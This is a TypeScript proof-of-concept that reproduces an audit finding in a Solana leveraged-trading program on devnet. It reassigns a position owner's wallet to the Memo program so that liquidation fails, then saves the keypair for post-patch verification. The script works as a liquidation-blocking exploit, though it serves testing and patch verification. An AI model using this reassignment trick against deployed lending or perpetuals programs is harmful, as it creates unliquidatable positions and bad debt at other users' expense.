// PoC for docs/archive/problem.md finding #1, run against the UNPATCHED program.
// Opens a position from a throwaway wallet, reassigns that wallet away from the System Program,
// pushes the price into liquidation territory, and records that `liquidate` fails with
// AccountNotSystemOwned. The throwaway keypair is saved so verify-devnet.ts can liquidate the
// same stuck position after the upgrade.
import fs from "node:fs";
import path from "node:path";
import {
  BN, LAMPORTS_PER_SOL, KEYS_DIR, MEMO_PROGRAM_ID, SystemProgram, Keypair,
  setup, fetchPythPrice, ensureMarket, ensurePool, setPrice, transferSol, assignAway,
  sendExpectingFailure, saveKeypair, saveResults, explorerTx, usd, step,
} from "./common.ts";

const THROWAWAY_FUNDING = 15_000_000; // 0.015 SOL
const COLLATERAL = 10_000_000; // 0.01 SOL (program minimum)
const LEVERAGE = 10;

const ctx = setup();
const { program, connection, wallet, market, vault, positionOf } = ctx;
const results: any = { program: ctx.programId.toBase58(), market: market.toBase58(), vault: vault.toBase58(), txs: {} };

step("Fetch live SOL/USD from Pyth (on-chain feed)");
const live = await fetchPythPrice();
results.livePrice = live;
console.log("live price:", usd(live));

step("Initialize market (if needed) and push live price");
const m = await ensureMarket(ctx, live);
results.txs[m.created ? "initializeMarket" : "updatePriceLive"] = m.sig;
console.log(m.created ? "market initialized" : "market already existed, price updated", explorerTx(m.sig));

step("Fund pool to 0.5 SOL (if needed)");
const fundSig = await ensurePool(ctx, 0.5 * LAMPORTS_PER_SOL);
if (fundSig) results.txs.fundPool = fundSig;
console.log("vault balance:", (await connection.getBalance(vault)) / LAMPORTS_PER_SOL, "SOL");

step("Create and fund throwaway wallet (0.015 SOL)");
const throwaway = Keypair.generate();
const keyFile = path.join(KEYS_DIR, "poc-prepatch.json");
saveKeypair(keyFile, throwaway);
results.throwaway = throwaway.publicKey.toBase58();
results.txs.fundThrowaway = await transferSol(ctx, throwaway.publicKey, THROWAWAY_FUNDING);
console.log("throwaway:", results.throwaway);

step("Open 0.01 SOL 10x long from the throwaway wallet (main wallet pays fees)");
const position = positionOf(throwaway.publicKey);
results.position = position.toBase58();
results.txs.openPosition = await program.methods
  .openPosition(true, new BN(COLLATERAL), LEVERAGE, new BN(0), new BN(0), 0)
  .accountsStrict({ market, vault, position, owner: throwaway.publicKey, systemProgram: SystemProgram.programId })
  .signers([throwaway])
  .rpc();
const pos = await program.account.position.fetch(position);
console.log("position", results.position, "entry", usd(pos.entryPrice), "size", usd(pos.sizeUsd));

step("SystemProgram.assign the throwaway wallet to the Memo program");
results.txs.assign = await assignAway(ctx, throwaway);
const info = await connection.getAccountInfo(throwaway.publicKey);
results.throwawayOwnerAfterAssign = info!.owner.toBase58();
if (!info!.owner.equals(MEMO_PROGRAM_ID)) throw new Error("assign did not take effect");
console.log("throwaway now owned by", results.throwawayOwnerAfterAssign);

step("Drop price 9.5% below entry (equity = 5% of collateral, below the 10% maintenance margin)");
const crashPrice = Math.floor((Number(pos.entryPrice.toString()) * 905) / 1000);
results.crashPrice = crashPrice;
results.txs.updatePriceCrash = await setPrice(ctx, crashPrice);
console.log("price set to", usd(crashPrice));

step("Attempt liquidate (expected to FAIL on the unpatched program)");
const tx = await program.methods
  .liquidate()
  .accountsStrict({
    market, vault, position,
    owner: throwaway.publicKey,
    liquidator: wallet.publicKey,
    systemProgram: SystemProgram.programId,
  })
  .transaction();
const attempt = await sendExpectingFailure(ctx, tx);
results.txs.liquidateFailed = attempt.sig;
results.liquidateError = attempt.err;
results.liquidateLogs = attempt.logs;
const notSystemOwned = attempt.logs.some((l: string) => l.includes("AccountNotSystemOwned"));
console.log("tx:", explorerTx(attempt.sig));
console.log("error:", JSON.stringify(attempt.err));
attempt.logs.filter((l: string) => l.includes("Error") || l.includes("failed")).forEach((l: string) => console.log("  ", l));
results.reproduced = attempt.err !== null && notSystemOwned;
console.log(results.reproduced ? "\n✅ Finding #1 reproduced: liquidate rejected with AccountNotSystemOwned" : "\n⚠️ Unexpected result");

step("Restore oracle to live Pyth price");
const liveAgain = await fetchPythPrice();
results.txs.updatePriceRestore = await setPrice(ctx, liveAgain);
console.log("price restored to", usd(liveAgain));

console.log("\nresults saved to", saveResults("poc-prepatch", results));
console.log("throwaway keypair saved to", keyFile, fs.existsSync(keyFile) ? "" : "(missing!)");
